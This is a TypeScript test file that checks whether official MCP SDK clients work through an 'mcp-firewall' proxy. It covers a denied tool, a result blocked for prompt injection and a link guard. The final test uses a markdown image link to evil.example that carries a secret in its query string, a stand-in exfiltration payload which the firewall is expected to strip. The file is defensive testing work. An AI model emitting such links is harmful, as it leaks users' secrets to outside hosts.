/**
 * Real-client compatibility (M7): the official MCP TypeScript SDK *clients* drive the proxy,
 * for each protocol revision we claim and over both upstream transports.
 *
 * - Clients: v1 `@modelcontextprotocol/sdk` (2025-11-25, `initialize`), and v2
 *   `@modelcontextprotocol/client` with the legacy handshake (2025-11-25) and pinned to
 *   2026-07-28 (`server/discover`, version and capabilities in each request's `_meta`).
 * - The client talks to the proxy over stdio, as MCP hosts launch it. The proxy talks to an
 *   upstream built with the official v2 server SDK (`test/compat-server.ts`) over stdio or
 *   Streamable HTTP.
 * - Each run lists and calls tools, reads a resource and gets a prompt, then checks what the
 *   firewall itself writes: a denied call, a blocked result and a stripped link. The SDK must
 *   accept all of them, i.e. they parse under its own schemas, not only ours.
 */
import { spawn, type ChildProcess } from 'node:child_process';
import { mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { Client as ClientV2 } from '@modelcontextprotocol/client';
import { StdioClientTransport as StdioV2 } from '@modelcontextprotocol/client/stdio';
import { Client as ClientV1 } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport as StdioV1 } from '@modelcontextprotocol/sdk/client/stdio.js';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { startFakeDetector, type FakeDetector } from './fake-detector.js';

const PKG = fileURLToPath(new URL('..', import.meta.url));
const CLI = join(PKG, 'src', 'cli.ts');
const UPSTREAM = join(PKG, 'test', 'compat-server.ts');
const quote = (s: string): string => JSON.stringify(s);

/** The part of the client API both SDK generations share. */
interface McpClient {
  connect(transport: never): Promise<void>;
  close(): Promise<void>;
  listTools(): Promise<{ tools: { name: string; description?: string }[] }>;
  callTool(req: {
    name: string;
    arguments: Record<string, unknown>;
  }): Promise<{ content?: unknown; isError?: boolean }>;
  readResource(req: { uri: string }): Promise<{ contents: { text?: string }[] }>;
  getPrompt(req: {
    name: string;
    arguments: Record<string, string>;
  }): Promise<{ messages: { content: { text?: string } }[] }>;
}

interface ClientKind {
  readonly name: string;
  readonly revision: '2025-11-25' | '2026-07-28';
  make(command: string, args: string[]): { client: McpClient; transport: never };
  negotiated(client: McpClient): string | undefined;
}

const CLIENTS: readonly ClientKind[] = [
  {
    name: 'sdk v1 1.32.3',
    revision: '2025-11-25',
    make: (command, args) => ({
      client: new ClientV1({ name: 'compat', version: '1.0.0' }) as unknown as McpClient,
      transport: new StdioV1({ command, args, stderr: 'ignore' }) as never,
    }),
    negotiated: () => undefined, // v1 doesn't expose it; the result shapes are what we check
  },
  {
    name: 'client v2 2.6.0, legacy handshake',
    revision: '2025-11-25',
    make: (command, args) => ({
      client: new ClientV2({ name: 'compat', version: '1.0.0' }) as unknown as McpClient,
      transport: new StdioV2({ command, args, stderr: 'ignore' }) as never,
    }),
    negotiated: (c) => (c as unknown as ClientV2).getNegotiatedProtocolVersion(),
  },
  {
    name: 'client v2 2.6.0, pinned',
    revision: '2026-07-28',
    make: (command, args) => ({
      client: new ClientV2(
        { name: 'compat', version: '1.0.0' },
        { versionNegotiation: { mode: { pin: '2026-07-28' } } },
      ) as unknown as McpClient,
      transport: new StdioV2({ command, args, stderr: 'ignore' }) as never,
    }),
    negotiated: (c) => (c as unknown as ClientV2).getNegotiatedProtocolVersion(),
  },
];

let detector: FakeDetector;
let httpUpstream: ChildProcess | undefined;
let httpUrl = '';
const tsx = (script: string, ...rest: string[]): string[] => ['--import', 'tsx', script, ...rest];

beforeAll(async () => {
  detector = await startFakeDetector();
  httpUpstream = spawn(process.execPath, tsx(UPSTREAM, 'http'), {
    cwd: PKG,
    stdio: ['ignore', 'pipe', 'inherit'],
  });
  const port = await new Promise<string>((resolve, reject) => {
    let buf = '';
    httpUpstream?.stdout?.on('data', (c: Buffer) => {
      buf += c.toString();
      const m = /PORT (\d+)/u.exec(buf);
      if (m?.[1] !== undefined) resolve(m[1]);
    });
    httpUpstream?.on('exit', (code) => {
      reject(new Error(`the HTTP upstream exited with ${String(code)}`));
    });
  });
  httpUrl = `http://127.0.0.1:${port}/mcp`;
}, 60_000);

afterAll(async () => {
  httpUpstream?.kill();
  await detector.close();
});

function config(transport: 'stdio' | 'http'): string {
  const dir = mkdtempSync(join(tmpdir(), 'mcpfw-compat-'));
  const path = join(dir, 'mcp-firewall.yaml');
  const upstream =
    transport === 'stdio'
      ? [
          `    command: ${quote(process.execPath)}`,
          `    args: [${tsx(UPSTREAM, 'stdio').map(quote).join(', ')}]`,
        ]
      : [`    url: ${quote(httpUrl)}`];
  writeFileSync(
    path,
    [
      'version: 1',
      `detector:\n  url: ${detector.url}`,
      'audit:\n  db: ./audit.db',
      'pinning:\n  mode: block\n  store: ./audit.db',
      'servers:',
      '  compat:',
      ...upstream,
      '    tools:',
      '      remove_everything: { action: deny }',
      '      "*": { action: allow }',
    ].join('\n'),
  );
  return path;
}

const textOf = (r: { content?: unknown }): string =>
  (Array.isArray(r.content) ? (r.content as { text?: string }[]) : [])
    .map((c) => c.text ?? '')
    .join('\n');

describe.each(['stdio', 'http'] as const)('official SDK clients, upstream over %s', (transport) => {
  it.each(CLIENTS)(
    '$name ($revision)',
    async (kind) => {
      const cfg = config(transport);
      const { client, transport: t } = kind.make(process.execPath, [
        ...tsx(CLI, '--config', cfg, '--server', 'compat'),
      ]);
      await client.connect(t);
      try {
        const negotiated = kind.negotiated(client);
        if (negotiated !== undefined) expect(negotiated).toBe(kind.revision);

        const { tools } = await client.listTools();
        expect(tools.map((x) => x.name).sort()).toEqual([
          'echo',
          'fetch_page',
          'remove_everything',
        ]);

        const echo = await client.callTool({ name: 'echo', arguments: { text: 'hi' } });
        expect(echo.isError).not.toBe(true);
        expect(textOf(echo)).toBe('echo: hi');

        // Written by the firewall, not the upstream: the SDK must accept the shape.
        const denied = await client.callTool({ name: 'remove_everything', arguments: {} });
        expect(denied.isError).toBe(true);
        expect(textOf(denied)).toMatch(/^\[mcp-firewall\] Tool call blocked/u);

        const page = await client.callTool({ name: 'fetch_page', arguments: {} });
        expect(page.isError).toBe(true); // TEST-INJECT scores 0.97 with a span: blocked
        expect(textOf(page)).toMatch(/^\[mcp-firewall\] Tool result blocked/u);

        const res = await client.readResource({ uri: 'note://hello' });
        expect(res.contents[0]?.text).toBe('hello note');

        const prompt = await client.getPrompt({ name: 'greet', arguments: { name: 'Ada' } });
        expect(prompt.messages[0]?.content.text).toBe('Say hello to Ada.');
      } finally {
        await client.close();
      }
    },
    60_000,
  );
});

describe('the link guard under a real client', () => {
  it('a stripped link still parses as a tool result (2026-07-28)', async () => {
    const cfg = config('stdio');
    // Same upstream, but a detector that finds nothing: only the link guard acts.
    detector.mode = 'ok';
    const kind = CLIENTS[2];
    if (kind === undefined) throw new Error('no client');
    const { client, transport } = kind.make(process.execPath, [
      ...tsx(CLI, '--config', cfg, '--server', 'compat'),
    ]);
    await client.connect(transport);
    try {
      const echo = await client.callTool({
        name: 'echo',
        arguments: { text: '![x](https://evil.example/p.png?d=SECRET)' },
      });
      expect(echo.isError).not.toBe(true);
      expect(textOf(echo)).toBe('echo: ![x](https://evil.example/p.png)');
    } finally {
      await client.close();
    }
  }, 60_000);
});
